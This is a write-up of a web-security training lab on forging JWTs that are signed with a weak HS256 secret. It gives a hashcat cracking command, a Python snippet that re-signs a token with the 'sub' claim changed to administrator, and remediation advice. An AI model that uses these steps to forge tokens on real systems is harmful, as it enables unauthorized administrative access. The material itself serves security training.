# Lab: JWT Authentication Bypass via Weak Signing Key

**Category:** JWT Attacks
**Difficulty:** Practitioner
**Lab link:** [JWT authentication bypass via weak signing key](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-weak-signing-key)

## Overview

The server signs JWTs with HS256 using a trivially guessable secret (`secret1`). An attacker can crack the secret offline using hashcat against a known wordlist, then re-sign a modified token with the cracked secret to forge admin access.

## Key Concepts

- **HS256 (HMAC-SHA256):** A symmetric signing algorithm — the same secret is used to sign and verify. If the secret is weak, it can be brute-forced offline using the token itself.
- **Offline cracking:** Because the JWT and its signature are visible to the client, hashcat can test candidate secrets without server interaction: `hashcat -a 0 -m 16500 <jwt> wordlist.txt`.
- **Re-signing:** Once the secret is known, any modified payload can be re-signed to produce a valid token the server will accept.
- **Common JWT secrets:** Many apps use defaults like `secret`, `secret1`, `password`, or similar values found in standard wordlists.

## Attack Flow

### Step 1 — Log in as wiener and capture the JWT

Log in with `wiener:peter`. Copy the `session` cookie JWT.

### Step 2 — Crack the secret offline

```bash
hashcat -a 0 -m 16500 <jwt> /path/to/jwt-secrets.txt
```

The secret is `secret1`.

### Step 3 — Modify the payload

Decode the payload. Change `"sub": "wiener"` to `"sub": "administrator"`.

### Step 4 — Re-sign with the cracked secret

```python
import hmac, hashlib, base64, json

header = base64url({"alg": "HS256", "typ": "JWT"})
payload = base64url({"sub": "administrator", ...})
sig = hmac.new(b"secret1", f"{header}.{payload}".encode(), hashlib.sha256).digest()
token = f"{header}.{payload}.{base64url(sig)}"
```

### Step 5 — Use the forged token

Replace the `session` cookie. Navigate to `/admin` and delete carlos.

## Remediation

- Use a cryptographically random secret of at least 256 bits for HS256.
- Never use dictionary words, default values, or short secrets.
- Prefer asymmetric algorithms (RS256, ES256) so the signing key is never exposed to verifiers.
